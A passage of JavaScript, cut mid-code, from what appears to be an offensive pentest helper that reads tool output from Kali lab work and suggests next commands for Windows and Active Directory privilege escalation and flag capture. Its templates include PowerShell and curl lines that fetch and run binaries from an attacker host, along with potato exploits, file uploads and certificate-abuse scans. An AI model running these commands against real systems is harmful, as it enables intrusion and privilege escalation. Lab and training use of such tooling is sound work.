        if (!_scopedPrior('privesc.semanagevolume').length && !_scopedPrior('privesc.serestore').length) {
          outcome.retireMove = true;
        }
      } else if (retireActId === 'bloodyad-acl' && outcome.kind === 'completed-negative' && !bloodyWritableProof
          && (/\bbloodyad\b[\s\S]*\bget\s+writable\b/i.test(command) || /distinguishedName:/i.test(text) || /\b(?:No writable objects|bloodyAD\.exceptions\.NoResultError)\b/i.test(text))) {
        if (!_scopedPrior('ad.acl_lead').length && !_scopedPrior('ad.control_paths').length) {
          outcome.retireMove = true;
        }
      } else if ((retireActId === 'bloodyad-acl' || retireActId === 'ad-acl-abuse') && outcome.kind === 'authorization-denied' && !bloodyWritableProof) {
        var remAclLeadFacts = _scopedPrior('ad.acl_lead').concat(_scopedPrior('ad.control_paths'), _scopedPrior('ad.attack_paths'));
        if (!remAclLeadFacts.length) {
          var aclTgtIp = (opts.context && opts.context.target) ? String(opts.context.target).trim() : '';
          var hasPriorWritableDone = retireActId === 'ad-acl-abuse'
            || /\bbloodyad\b[\s\S]*\bget\s+writable\b/i.test(command)
            || !!(engForCtx && Array.isArray(engForCtx.activities) && engForCtx.activities.some(function (pa) {
              if (!pa || !pa.outcome || !pa.outcome.conclusive) return false;
              if ((pa.action_id || pa.actionId) !== 'bloodyad-acl') return false;
              var paTgt = pa.target || (/^host:/.test(pa.scope || '') ? pa.scope.slice(5) : '');
              if (aclTgtIp && paTgt && paTgt !== aclTgtIp) return false;
              var paCmd = String(pa.command || pa.dispatch || '');
              return /\bbloodyad\b[\s\S]*\bget\s+writable\b/i.test(paCmd) && (pa.outcome.kind === 'completed-negative' || pa.outcome.retireMove === true);
            }));
          if (hasPriorWritableDone) outcome.retireMove = true;
        }
      } else if (retireActId === 'stored-credentials' && outcome.kind === 'completed-negative') {
        var testedScKind = (/cmdkey/i.test(command) || /Currently stored credentials:/i.test(text)) ? 'cmdkey'
          : (/Winlogon/i.test(command) ? 'autologon'
          : (/PuTTY/i.test(command) ? 'putty'
          : (/vnc/i.test(command) ? 'vnc' : '')));
        var remKinds = Object.create(null);
        _scopedPrior('privesc.stored_credentials').forEach(function (f) {
          var ks = f.value && Array.isArray(f.value.kinds) ? f.value.kinds : [];
          ks.forEach(function (k) { if (k) remKinds[String(k).toLowerCase()] = 1; });
        });
        if (testedScKind) delete remKinds[testedScKind];
        if (Object.keys(remKinds).length === 0) outcome.retireMove = true;
      }
    }
    if (retireActId === 'mssql-linked-server' && outcome.kind === 'completed-negative' && outcome.retireCommand && isMssqlNoLinkedServers
        && !_scopedPrior('mssql.linked_servers').length && !_scopedPrior('db.linked_server').length) {
      outcome.retireMove = true;
    }
    var wb = OBOL.workbench;
    var cleanUsr = String(context.principal || '').replace(/^.*[\\/]/, '').replace(/@.*$/, '');
    var rawDom = String(context.targetDomain || context.authRealm || '').trim();
    var validDom = (/[a-zA-Z0-9-]+\.[a-zA-Z]{2,}|[a-zA-Z][a-zA-Z0-9-]{1,}/.test(rawDom)) ? rawDom : '';
    var factsFromCtx = (context && (Array.isArray(context.facts) ? context.facts : (context.facts && Array.isArray(context.facts.facts) ? context.facts.facts : []))) || [];
    var allFacts = [].concat(prevArr, facts, factsFromCtx);
    var ctxParams = { target: context.target || '', domain: validDom, user: cleanUsr, locus: context.locus || (opts.context && opts.context.locus) || '', actionId: context.actionId || '', facts: allFacts, isPivotBlackhole: isPivotBlackhole };
    outcome.baselines = (wb && wb.scanBenignBaselines) ? wb.scanBenignBaselines(text, command) : _builtinBaselines(text, command);
    var wbFixes = (wb && wb.diagnoseErrors) ? wb.diagnoseErrors(text, command, ctxParams) : [];
    var builtinFixes = _builtinErrorFixes(text, ctxParams, command);
    var aliasMap = { 'err-host-down': 'host-down', 'err-clock-skew': 'krb-skew', 'err-spn-ip': 'krb-spn-ip', 'err-no-tty': 'sudo-no-tty', 'err-pubkey': 'ssh-pubkey' };
    var mergedFixes = wbFixes.slice();
    builtinFixes.forEach(function (bf) {
      var canonicalId = aliasMap[bf.id] || bf.id;
      if (!mergedFixes.some(function (wf) { return wf.id === bf.id || wf.id === canonicalId; })) {
        mergedFixes.push(bf);
      }
    });
    outcome.errorFixes = isCompletedNmapScan ? [] : mergedFixes;
    if (outcome.baselines && outcome.baselines.length && outcome.kind === 'unknown' && !truncated && !parsedError && !environment && !proof.length) {
      set('completed-negative', outcome.baselines[0].title || 'Operation completed; benign baseline',
        outcome.baselines[0].detail || 'The output matches a standard benign OS baseline with no escalation vector.',
        outcome.baselines[0].next || 'Pivot to the next enumeration vector.', 'complete', 'continue', true);
    }
    return outcome;
  }
  var _STOCK_SUID = { passwd: 1, su: 1, sudo: 1, mount: 1, umount: 1, chsh: 1, chfn: 1, newgrp: 1, gpasswd: 1, fusermount: 1, fusermount3: 1, ping: 1, ping6: 1, pppd: 1, 'openssh-keysign': 1, 'ssh-keysign': 1, 'dbus-daemon-launch-helper': 1, eject: 1, 'snap-confine': 1, 'snap-device-helper': 1, 'polkit-agent-helper-1': 1, unix_chkpwd: 1, chage: 1, expiry: 1, at: 1, crontab: 1 };
  function _builtinBaselines(text, command) {
    var t = String(text || ''), out = [];
    var suidLines = t.split(/\r?\n/).map(function (l) { return l.trim(); }).filter(function (l) { return /^\/(?:usr\/|bin\/|sbin\/|lib\/|snap\/)\S+$/.test(l); });
    if (suidLines.length >= 2 || (/find\b.*-perm/i.test(command || '') && suidLines.length >= 1)) {
      var stock = [], custom = [];
      suidLines.forEach(function (p) { var b = p.split('/').pop(); if (_STOCK_SUID[b] || /^\/snap\/(?:core\d*|snapd|bare|gtk-common-themes|gnome-[^/]+)\//i.test(p)) stock.push(b); else custom.push(p); });
      if (stock.length && !custom.length) {
        out.push({ id: 'benign-suid', title: 'SUID Scan Complete: Only Standard OS Binaries Found (' + stock.length + ' ignored)', verdict: 'Dead End (Benign Baseline)', detail: 'All ' + stock.length + ' SUID binaries (' + stock.slice(0, 6).join(', ') + (stock.length > 6 ? '...' : '') + ') are default OS binaries with no GTFOBins SUID escape.', next: 'Pivot to sudo -l, capabilities (getcap -r / 2>/dev/null), or cron jobs.' });
      }
    }
    if (/PRIVILEGES INFORMATION/i.test(t) || /\bSeChangeNotifyPrivilege\b/i.test(t)) {
      if (!/\b(SeImpersonatePrivilege|SeAssignPrimaryTokenPrivilege|SeBackupPrivilege|SeRestorePrivilege|SeDebugPrivilege|SeTakeOwnershipPrivilege|SeLoadDriverPrivilege|SeManageVolumePrivilege)\b/i.test(t)) {
        out.push({ id: 'benign-whoami-priv', title: 'Windows Token Privileges: Standard Low-Privilege Account', verdict: 'Dead End (No Token Escalation)', detail: 'Only baseline user privileges are present. SeImpersonatePrivilege and SeBackupPrivilege are absent.', next: 'Check group memberships (whoami /groups), stored credentials (cmdkey /list), services, or PowerShell history.' });
      }
    }
    if (/Sorry,\s+user\s+\S+\s+may not run sudo|is not allowed to run sudo|is not in the sudoers file/i.test(t)) {
      out.push({ id: 'benign-sudo-denied', title: 'Sudo Check Complete: Account Has Zero Sudo Rules', verdict: 'Dead End (No Sudo Rights)', detail: 'The sudoers policy explicitly denies sudo execution for this user.', next: 'Move on to SUID/capabilities, cron jobs, internal localhost ports (ss -tlnp), or config files.' });
    }
    return out;
  }
  function _safeTok(s, fb) {
    var v = String(s || '').trim().replace(/['"\\$`;&|<>\r\n]/g, '');
    return v || fb;
  }
  function _builtinErrorFixes(text, vals, command) {
    var t = String(text || ''), cmd = String(command || ''), out = [], tgt = _safeTok(vals && vals.target, '{{target}}'), rawDom = _safeTok(vals && vals.domain, ''), dom = (/[a-zA-Z0-9-]+\.[a-zA-Z]{2,}|[a-zA-Z][a-zA-Z0-9-]{1,}/.test(rawDom)) ? rawDom : '{{domain}}', usr = _safeTok(vals && vals.user, '{{user}}');
    var isZeroOpenBlackhole = !!(vals && vals.isPivotBlackhole) || _isPivotBlackholeScan(t, cmd, (vals && vals.facts) || [], null);
    if (!isZeroOpenBlackhole && (/\bnmap\b|\bmasscan\b/i.test(cmd) || /<nmaprun\b|Nmap scan report for/i.test(t)) && /\bNmap done:\s*\d+ IP address(?:es)?\s*\([1-9]\d* hosts? up\)\s*scanned|<finished\b[^>]*\bexit=["']success["']/i.test(t)) return [];
    var activeEngFix = (OBOL.store && OBOL.store.active) ? OBOL.store.active() : null;
    var resolvedSubnet = (OBOL.pack && typeof OBOL.pack.resolvePivotSubnet === 'function')
      ? OBOL.pack.resolvePivotSubnet((vals && vals.facts) || [], activeEngFix, tgt === '{{target}}' ? '' : tgt, cmd + '\n' + t)
      : '10.10.10.0/24';
    var isNonInteractiveSudo = /\bsudo\s+-n\b/i.test(cmd) || /^(?:linux-enum|linpeas)\b/i.test(cmd) || (/\buid=\d+\(/.test(t) && /\bLinux\s+\S+\s+\d/.test(t));
    var tNoTty = isNonInteractiveSudo ? t.replace(/^[^\r\n]*sudo:\s*a password is required[^\r\n]*$/gim, '') : t;
    if (/Note:\s*Host seems down|0 hosts up/i.test(t)) {
      var hdIsPivot = Boolean((vals && vals.isPivotBlackhole) || /\bproxychains/i.test(cmd) || (activeEngFix && OBOL.pack && typeof OBOL.pack.isPivotRoutedTarget === 'function' && tgt !== '{{target}}' && OBOL.pack.isPivotRoutedTarget(vals && vals.facts, activeEngFix, tgt)));
      var hdFixCmd = hdIsPivot
        ? 'nmap -sT -Pn -p- --min-rate 2000 --open ' + tgt
        : (/\s-Pn\b/.test(cmd) ? 'nmap -Pn -p- --min-rate 3000 -T4 ' + tgt : 'nmap -Pn -p- --min-rate 3000 -T4 ' + tgt);
      out.push({ id: 'err-host-down', title: 'Nmap Blocked by Ping Filter', why: 'ICMP echo requests are dropped by the firewall.', fixCmd: hdFixCmd });
    }
    if (/KRB_AP_ERR_SKEW|clock skew too great|time difference too large/i.test(t)) {
      var skewWrapPrefix = 'faketime "$(DC_T=$(rdate -n -p ' + tgt + ' 2>/dev/null || net time -S ' + tgt + ' 2>/dev/null); date -d "${DC_T:-now}" \'+%Y-%m-%d %H:%M:%S\')"';
      var skewCmdLine = String(cmd || '').replace(/^(?:[^\r\n]*\r?\n)?[ \t]*└─[$#][ \t]*|^(?:\([^)\r\n]+\)\s*)?(?:PS\s+[A-Za-z]:\\[^>]*>|C:\\[^>]*>|[A-Za-z0-9._-]+@[A-Za-z0-9._-]+:[^$#\r\n]*[$#]|[$#>])[ \t]*/i, '').trim();
      var m2Split = /^\s*mkdir\s+-p\s+\S+\s*&&\s*([\s\S]+)$/.exec(skewCmdLine);
      if (m2Split) skewCmdLine = m2Split[1].trim();
      var krbFixCmd;
      if (skewCmdLine && !/^\s*faketime\b/i.test(skewCmdLine) && !/[;\r\n]|&&|\|\|/.test(skewCmdLine)) {
        krbFixCmd = skewWrapPrefix + ' ' + skewCmdLine;
      } else if (dom !== '{{domain}}' && usr !== '{{user}}') {
        krbFixCmd = skewWrapPrefix + " impacket-getTGT '" + dom + "/" + usr + "' -dc-ip " + tgt;
      } else {
        krbFixCmd = 'DC_T=$(rdate -n -p ' + tgt + ' 2>/dev/null || net time -S ' + tgt + ' 2>/dev/null) && echo "DC time: $DC_T" && faketime "$(date -d "${DC_T:-now}" \'+%Y-%m-%d %H:%M:%S\')" date';
      }
      out.push({ id: 'err-clock-skew', title: 'Kerberos Clock Skew (>5m Drift)', why: 'Kali clock differs from the Domain Controller; run under faketime without mutating your system clock.', fixCmd: krbFixCmd });
    }
    if (/KDC_ERR_S_PRINCIPAL_UNKNOWN|Server not found in Kerberos database/i.test(t)) out.push({ id: 'err-spn-ip', title: 'Kerberos Principal Unknown (Use FQDN, Not IP)', why: 'Kerberos requires the host FQDN rather than an IP address.', fixCmd: "echo '" + tgt + " " + dom + "' | sudo tee -a /etc/hosts" });
    if (/sudo:\s*(?:no tty present|a (?:terminal|password) is required)/i.test(tNoTty)) out.push({ id: 'err-no-tty', title: 'Interactive PTY Required for sudo', why: 'Dumb shell cannot prompt for a password.', fixCmd: 'python3 -c \'import pty;pty.spawn("/bin/bash")\'' });
    var factsArr = (vals && Array.isArray(vals.facts)) ? vals.facts : [];
    var errSshKey = '';
    var errKeyM = /(?:^|\s)-i\s+['"]?([^\s'"`;&|]+)['"]?/.exec(cmd);
    if (errKeyM && errKeyM[1] && !/\.pub$/i.test(errKeyM[1])) errSshKey = errKeyM[1];
    if (!errSshKey) {
      for (var ski = 0; ski < factsArr.length; ski++) {
        var skf = factsArr[ski];
        if (skf && skf.state !== 'refuted' && /^(?:loot\.ssh_key|credential\.ssh_key|ssh\.private_key)$/.test(skf.kind || '') && skf.value) {
          var candSk = skf.value.path || skf.value.keyPath || skf.value.file || '';
          if (candSk && !/\.pub$/i.test(candSk)) { errSshKey = candSk; break; }
        }
      }
    }
    var pubUsr = usr;
    if (!pubUsr || pubUsr === '{{user}}') {
      var sshUsrM = /\bssh\b[^\r\n]*?(?:-l\s+([A-Za-z0-9_.-]+)|([A-Za-z0-9_.-]+)@[0-9A-Za-z.-]+)/i.exec(cmd)
        || /^\s*([A-Za-z0-9_.-]+)@[0-9A-Za-z.-]+:\s*Permission denied/im.exec(t);
      if (sshUsrM) pubUsr = _safeTok(sshUsrM[1] || sshUsrM[2], '{{user}}');
    }
    if (/Permission denied \(publickey/i.test(t)) {
      var pubUsedKeyAlready = !!(errSshKey && /(?:^|\s)-i\s+/.test(cmd));
      var pubFixCmd = pubUsedKeyAlready
        ? ('chmod 600 ' + errSshKey + ' && ssh-keygen -y -f ' + errSshKey + ' && ssh -i ' + errSshKey + ' -o BatchMode=yes ' + pubUsr + '@' + tgt)
        : ('ssh -i ' + (errSshKey || 'id_rsa') + ' -o BatchMode=yes ' + pubUsr + '@' + tgt);
      var pubWhy = pubUsedKeyAlready
        ? ('The SSH key ' + errSshKey + ' was rejected by ' + pubUsr + '@' + tgt + '. Check permissions (chmod 600), verify the public key (ssh-keygen -y -f), and confirm the username or whether this key belongs to another host.')
        : 'sshd only accepts SSH private keys.';
      out.push({ id: 'err-pubkey', title: 'SSH Refused Password Login (PublicKey Only)', why: pubWhy, fixCmd: pubFixCmd });
    }
    if (/(?:^|[\r\n])\s*-?(?:\/(?:usr\/(?:local\/)?)?bin\/)?(?:ba|da|a|z|k|c|tc)?sh:\s*(?:event not found:|![^\r\n:]*:\s*event not found\b)/i.test(t)) {
      var zshFixedCmd = (cmd && /#!/.test(cmd))
        ? cmd.replace(/#!/g, '#\\041')
        : ((cmd && /"[^"\r\n]*![^"\r\n]*"/.test(cmd))
          ? cmd.replace(/"([^"\r\n]*![^"\r\n]*)"/g, function (_, inner) { return "'" + inner.replace(/'/g, "'\\''") + "'"; })
          : "echo '[!] Use single quotes around ! status strings'");
      out.push({
        id: 'err-shell-history-expansion',
        title: 'Kali zsh Expanded ! History Token Inside Double Quotes',
        why: 'Interactive Kali zsh (BANG_HIST) expands unescaped ! tokens (including [!] status tags or #!/bin/bash inside nested single quotes) whenever outer double quotes wrap the text, aborting with zsh: event not found before running. Move the string into single quotes or use POSIX octal \\041.',
        fixCmd: zshFixedCmd
      });
    }
    if (((vals && vals.actionId === 'flag-hunt-root-linux') || (/(?:^|[\s;|&])find\s+\/root\b/i.test(cmd) && /(?:proof|root)\.txt/i.test(cmd)))
        && /\buid=[1-9]\d*\(/.test(t) && !/\b(?:e?uid)=0\(/i.test(t) && !/^\s*root\s*$/im.test(t)) {
      var suidHelperFix = '';
      for (var shi = factsArr.length - 1; shi >= 0; shi--) {
        var shf = factsArr[shi];
        if (shf && shf.value && shf.value.helper_bin) { suidHelperFix = shf.value.helper_bin; break; }
      }
      if (!suidHelperFix) {
        var hmFix = /(\/(?:tmp|var\/tmp|dev\/shm)\/(?:\.?root(?:bash|shell)|rootshell))\b/i.exec(cmd + '\n' + t);
        if (hmFix && hmFix[1]) suidHelperFix = hmFix[1];
      }
      if (!suidHelperFix && factsArr.some(function (f) { return f && f.kind === 'access.root' && f.value && f.value.method === 'suid-shell'; })) {
        suidHelperFix = '/tmp/rootbash';
      }
      out.push({
        id: 'err-root-flag-unprivileged',
        title: 'Root Flag Command Executed Outside Elevated Root Shell',
        why: 'The command printed uid!=0 (unprivileged user) because your previous escalation exited after a one-shot -c check (or nested single quotes in -c \x27...\x27 broke find /root). Enter the interactive elevated shell first, then run the root flag command inside the # prompt.',
        fixCmd: suidHelperFix ? (suidHelperFix + ' -p') : 'sudo su -'
      });
    }
    var hasCapturedAnyFlagFix = factsArr.some(function (f) {
      return f && f.state === 'supported' && (f.kind === 'objective.local_flag' || f.kind === 'objective.root_flag');
    });
    if (!hasCapturedAnyFlagFix
        && ((vals && (vals.actionId === 'flag-hunt-linux' || vals.actionId === 'flag-hunt-windows'))
          || (/(?:^|[\s;|&])(?:cat|type|head|tail|more|less|Get-Content|gc)\b[^\r\n]*(?:local|user)\.txt/i.test(cmd)))
        && /(?:[A-Za-z0-9_./-]+:\s+Permission denied\b|Access to the path\s+['"][^'"\r\n]+['"]\s+is denied|CategoryInfo\s*:\s*PermissionDenied|UnauthorizedAccessException)/i.test(t)) {
      var isWinPermFix = (vals && vals.actionId === 'flag-hunt-windows') || /\b(?:type|Get-Content|gc)\b|CategoryInfo\s*:\s*PermissionDenied|UnauthorizedAccessException/i.test(cmd + '\n' + t);
      out.push({
        id: 'err-flag-permission-denied',
        title: 'Local Flag Exists but Current Shell Lacks Read Permission',
        why: 'The target flag file exists on host, but the current unprivileged shell lacks read permission (for example 0640 root:root or Administrator-only ACL). Escalate locally first and capture the flag automatically once elevated.',
        fixCmd: isWinPermFix ? 'whoami /priv; systeminfo | findstr /B /C:"OS"' : 'sudo -n -l 2>/dev/null; find / -perm -4000 -type f 2>/dev/null; ls -la /usr/local/ 2>/dev/null'
      });
    }
    var kaliMisplacedRe = /\b(?:nxc|netexec|impacket-\S+|nmap|chisel\s+server|ligolo-proxy|sudo\s+ip|python3?\s+(?:-m\s+http\.server|-c\s+[^\r\n]*(?:SimpleHTTPRequestHandler|ThreadingHTTPServer))|mkdir\s+-p\s+\S+|updog|php\s+-S|certipy(?:-ad)?|bloodyad|bloodhound-python|responder|faketime|tee\s+-a\s+\/etc\/hosts)\b/i;
    var hasKaliToolInTargetPs = kaliMisplacedRe.test(cmd + '\n' + t);
    var hasPsSepErr = /The token '(?:&&|\|\|)' is not a valid statement separator in this version|The ampersand \(&\) character is not allowed|\bAmpersandNotAllowed\b/i.test(t);
    var psSepTokFound = /\|\|'/.test(t) ? '||' : (/The ampersand \(&\)|AmpersandNotAllowed/i.test(t) ? '&' : '&&');
    if (hasPsSepErr && !hasKaliToolInTargetPs) {
      var singleLineCmd = cmd && !/\r?\n/.test(cmd) ? cmd.trim() : '';
      var psSepFixCmd = (singleLineCmd && /\s(?:&&|\|\||&)\s/.test(singleLineCmd))
        ? singleLineCmd.replace(/\s+(?:&&|\|\||&)\s+/g, '; ')
        : 'whoami /all; hostname; ipconfig /all';
      out.push({
        id: 'err-powershell-separator',
        title: 'PowerShell Rejected cmd.exe ' + psSepTokFound + ' Operator',
        why: 'Evil-WinRM and Windows PowerShell 5.1 reject top-level cmd.exe & / && / || command chaining outside quotes. Replace top-level separators with semicolons (;) or wrap the command cleanly.',
        fixCmd: psSepFixCmd
      });
    }
    if (/\bis not recognized as (?:an internal or external command|the name of a cmdlet)\b|\[-\]\s*Error executing (?:powershell )?command/i.test(t)) {
      if (hasKaliToolInTargetPs && /\*Evil-WinRM\*\s+PS\b|\bis not recognized as (?:an internal or external command|the name of a cmdlet)\b/i.test(t) && !hasPsSepErr) {
        out.push({
          id: 'err-kali-cmd-in-target-shell',
          title: 'Kali Command Pasted Into Evil-WinRM Target Shell',
          why: 'This is a Kali command that was pasted into the Evil-WinRM target prompt instead of a local (kali@kali) bash terminal.',
          fixCmd: kaliMisplacedRe.test(cmd) ? cmd : ''
        });
      } else if (!hasKaliToolInTargetPs) {
        var missingFileM = /The term '(?:\.[\\/])?([A-Za-z0-9_.-]+\.[A-Za-z0-9]+)' is not recognized/i.exec(t)
          || /'([A-Za-z0-9_.-]+\.[A-Za-z0-9]+)' is not recognized as an internal/i.exec(t)
          || /([A-Za-z0-9_.-]+\.[A-Za-z0-9]+)\s*:\s*The term/i.exec(t);
        var missingFile = missingFileM ? _safeTok(missingFileM[1], 'PrintSpoofer64.exe') : 'PrintSpoofer64.exe';
        var usesDotSlash = /(?:^|[\s"'])\.[\\/]/.test(cmd + '\n' + t);
        var isEvilWinRM = /\*Evil-WinRM\*\s+PS\b/i.test(t) || factsArr.some(function (f) { return f && f.kind === 'winrm.authenticated'; });
        var fixCmd;
        if (isEvilWinRM && usesDotSlash) {
          if (missingFile.toLowerCase() === 'godpotato.exe') {
            fixCmd = 'upload /home/kali/.obol/arsenal/www/GodPotato-NET4.exe GodPotato.exe';
          } else {
            fixCmd = 'upload /home/kali/.obol/arsenal/www/' + missingFile;
          }
        } else {
          fixCmd = 'iwr -Uri http://{{lhost}}:80/' + missingFile + ' -OutFile ' + (usesDotSlash ? ('.\\' + missingFile) : ('C:\\Windows\\Temp\\' + missingFile)) + ' -UseBasicParsing';
        }
        out.push({ id: 'err-ps-not-recognized', title: 'Remote Binary or Script Not Found on Target', why: 'PowerShell reported that the executable or cmdlet path does not exist on the target filesystem yet.', fixCmd: fixCmd });
      }
    }
    if (/WinRM::WinRMHTTPTransportError|WinRM::FS::Core::FileTransporter|Bad HTTP response returned from server|Could not decrypt NTLM message|\bError:\s*upload failed\b|Warning:\s*Cleaning up and exiting|(?:Upload failed|OpenRead)[\s\S]{0,400}?because it is being used by another process|because it is being used by another process[\s\S]{0,400}?(?:Upload failed|OpenRead)/i.test(t)) {
      var upFileM = /\bUploading\s+\S*?[\\/]([A-Za-z0-9_.-]+\.[A-Za-z0-9]+)\b/i.exec(t)
        || /\bupload\s+(?:\S*?[\\/])?([A-Za-z0-9_.-]+\.[A-Za-z0-9]+)\b/i.exec(cmd + '\n' + t)
        || /OpenRead[^\r\n]*?[\\/]([A-Za-z0-9_.-]+\.[A-Za-z0-9]+)\b/i.exec(t)
        || /[\\/]([A-Za-z0-9_.-]+\.(?:exe|ps1|dll|bat|zip))['"]?\s+because it is being used by another process/i.exec(t);
      var upFile = upFileM ? _safeTok(upFileM[1], 'PrintSpoofer64.exe') : 'PrintSpoofer64.exe';
      var hasSmbAuthFix = factsArr.some(function (f) { return f && f.state !== 'refuted' && f.kind === 'smb.authenticated'; });
      var hasAdminFix = factsArr.some(function (f) { return f && f.state !== 'refuted' && (f.kind === 'access.admin' || f.kind === 'access.system'); });
      var isWinpeasFail = /winpeas/i.test(upFile) || (vals && vals.actionId === 'windows-enum');
      var winrmFixFile = /winpeas/i.test(upFile) ? 'winPEASx64.exe' : upFile;
      var winrmFixCmd = (hasSmbAuthFix && hasAdminFix)
        ? ("nxc smb " + tgt + " -u '" + usr + "' -p '{{password}}' --put-file ~/.obol/arsenal/www/" + winrmFixFile + " '\\Windows\\Temp\\" + winrmFixFile + "'")
        : (isWinpeasFail
          ? ("powershell -NoP -Ep Bypass -c \"[Console]::OutputEncoding=[Text.Encoding]::UTF8; iwr -Uri 'http://{{lhost}}:{{lhttp_port|80}}/" + winrmFixFile + "' -OutFile ([IO.Path]::GetTempPath()+'wp.exe') -UseBasicParsing -EA Stop; & ([IO.Path]::GetTempPath()+'wp.exe') | Tee-Object -FilePath ([IO.Path]::GetTempPath()+'wp.txt')\"")
          : ('curl.exe -fsSL http://{{lhost}}:8000/' + upFile + ' -o C:\\Windows\\Temp\\' + upFile));
      var winrmFixDest = isWinpeasFail ? '%TEMP%\\wp.exe' : ('C:\\Windows\\Temp\\' + upFile);
      out.push({
        id: 'err-winrm-upload',
        title: 'Evil-WinRM Built-In upload Failed (WSMan HTTP 400 / Locked Partial File)',
        why: isWinpeasFail
          ? 'Evil-WinRM upload failed over WSMan SOAP chunking (HTTP 400 / NTLM sealing / locked partial file). First start the Dual GET+POST HTTP Receiver (RUN ON KALI) in Set Up First on :{{lhttp_port|80}}, then switch to Method 2 (HTTP + Pull-Back) or upload lightweight ~40 KB winPEAS.bat on Method 3.'
          : 'Evil-WinRM\'s built-in upload chunks files over WSMan and frequently fails with HTTP 400 / NTLM sealing errors on large binaries (WinRM::WinRMHTTPTransportError, FileTransporter) or leaves a locked partial file in your working directory ("being used by another process"). Stage over HTTP into a clean user-writable path (' + winrmFixDest + ') instead.',
        fixCmd: winrmFixCmd
      });
    }
    if (/\[REMOVED\]\s*Arg moved to the ldap protocol/i.test(t)) {
      out.push({ id: 'err-nxc-users-ldap', title: 'NetExec --users Moved From SMB to LDAP Protocol', why: 'Recent NetExec releases moved --users enumeration from nxc smb to nxc ldap (or use --rid-brute over SMB).', fixCmd: "nxc ldap " + tgt + " -u '" + usr + "' -p '{{password}}' --users" });
    }
    if (/Login failed\.\s*The login is from an untrusted domain[\s\S]{0,160}?--local-auth/i.test(t)) {
      out.push({ id: 'err-nxc-mssql-local-auth', title: 'MSSQL Auth Mode Mismatch (Add or Omit --local-auth)', why: 'NetExec attempted Windows domain authentication for a local SQL Server login (such as sa), or vice versa.', fixCmd: "nxc mssql " + tgt + " -u '" + usr + "' -p '{{password}}' --local-auth" });
    }
    if (/UNEXPECTED_EOF_WHILE_READING|socket ssl wrapping error/i.test(t)) {
      out.push({ id: 'err-certipy-ssl', title: 'LDAPS TLS Handshake Failed (Use -scheme ldap)', why: 'Certipy defaulted to LDAPS (port 636), which is not configured with a valid TLS listener on this host.', fixCmd: "certipy-ad find -u '" + usr + "@" + dom + "' -p '{{password}}' -dc-ip " + tgt + " -scheme ldap -vulnerable -stdout" });
    }
    if (/dns\.resolver\.(?:LifetimeTimeout|NoNameservers)|The DNS operation timed out/i.test(t)) {
      out.push({ id: 'err-bloodhound-dns-tcp', title: 'BloodHound DNS Query Timed Out Over UDP', why: 'Python dnspython timed out querying the domain controller over UDP port 53.', fixCmd: "bloodhound-python -d " + dom + " -u '" + usr + "' -p '{{password}}' -ns " + tgt + " --dns-tcp -c All --zip" });
    }
    if (/;;\s*communications error to \S+:\s*(?:timed out|end of file)|;;\s*no servers could be reached/i.test(t)) {
      out.push({ id: 'err-dig-tcp', title: 'DNS Query or AXFR Timed Out Over UDP (Add +tcp)', why: 'Zone transfers (AXFR) and large DNS responses require TCP port 53 (+tcp).', fixCmd: 'dig +tcp @' + tgt + ' ' + dom + ' AXFR' });
    }
    if (/^\s*\[-\]\s*list index out of range\b|\bException:\s*Connection closed!/im.test(t)) {
      out.push({ id: 'err-ad-not-dc', title: 'AD / LDAP Query Targeted a Member Server Instead of the DC', why: 'The target host closed the LDAP/Kerberos connection or returned an emptyNamingContext because it is a member server, not a Domain Controller.', fixCmd: 'nxc smb ' + tgt });
    }
    if (/The system cannot find the path specified\./i.test(t) && /\bssh\b/i.test(cmd)) {
      out.push({ id: 'err-ssh-windows-shell', title: 'Windows OpenSSH Default Shell is cmd.exe (Linux Command Rejected)', why: 'This host runs Windows OpenSSH with cmd.exe as its default shell, so Linux sh/uname commands fail.', fixCmd: "ssh " + usr + "@" + tgt + " 'whoami /all & ipconfig /all'" });
    }
    var pyModM = /(?:ModuleNotFoundError|ImportError):\s*No module named ['"]?([A-Za-z0-9_.-]+)['"]?/.exec(t);
    if (pyModM) {
      var modName = _safeTok(pyModM[1], 'requests');
      if (modName === 'http.__main__' || modName === 'http') {
        out.push({ id: 'err-python-http-server', title: 'Incorrect HTTP Server Module Name (Use http.server)', why: 'Python 3 uses the http.server module name rather than http.', fixCmd: 'python3 -m http.server 8000' });
      } else {
        var pipPkg = (modName === 'Crypto' || modName === 'Cryptodome') ? 'pycryptodome' : modName;
        out.push({ id: 'err-python-module', title: 'Missing Python Module (' + modName + ')', why: 'The Python script failed because ' + modName + ' is not installed in the active Python environment.', fixCmd: 'python3 -m venv /tmp/edb-venv && /tmp/edb-venv/bin/pip install ' + pipPkg });
      }
    }
    if (/Traceback\s*\(most recent call last\):[\s\S]{0,800}?AttributeError:\s*'bytes' object has no attribute 'encode'|File\s+"[^"\r\n]+",\s*line\s+\d+[\s\S]{0,400}?(?:SyntaxError:\s*(?!Missing parentheses in call to 'print'|Non-ASCII character '\\x)[^\r\n]+|IndentationError:\s*[^\r\n]+)/i.test(t)) {
      var scriptMatch = /([A-Za-z0-9_.-]+\.py)\b/.exec(t + '\n' + cmd);
      var scriptPy = scriptMatch ? _safeTok(scriptMatch[1], 'exploit.py') : 'exploit.py';
      out.push({
        id: 'err-exploit-script-bug',
        title: 'Python PoC Script Syntax or Bytes Encoding Crash (' + scriptPy + ')',
        why: 'The local Python exploit script aborted before contacting the target (for example double-.encode() on bytes in 51010_p.py or an unpatched multiline f-string / backslash SyntaxError). Re-copy the updated Step 2 command or verify syntax with py_compile before executing.',
        fixCmd: 'python3 -m py_compile ' + scriptPy
      });
    }
    if (/\bConnectionRefusedError:\s*\[Errno\s*111\]\s*Connection refused/i.test(t)
        && ((vals && vals.actionId === 'mobile-mouse-rce') || /\b51010(?:_p)?\.py\b|\b(?:9099|1978)\b/i.test(cmd + '\n' + t))) {
      var mmErrPortM = /\b(?:9099|1978)\b/.exec(cmd + '\n' + t);
      var mmErrPort = mmErrPortM ? mmErrPortM[0] : '9099';
      out.push({
        id: 'err-mobile-mouse-port-refused',
        title: 'Target Mobile Mouse Port ' + mmErrPort + ' Refused Connection (Errno 111)',
        why: 'The local loopback check succeeded, but ' + tgt + ':' + mmErrPort + ' actively returned TCP RST. Verify the port is listening (App may have closed or target VM rebooted/reset) before retrying Step 2.',
        fixCmd: 'nc -zv ' + tgt + ' ' + mmErrPort + ' || nmap -Pn -p ' + mmErrPort + ' ' + tgt
      });
    }
    if ((vals && vals.actionId === 'weak-service-permissions' || /\bsc(?:\.exe)?\s+(?:stop|start|query)\b|Restart failed or locked/i.test(cmd + '\n' + t))) {
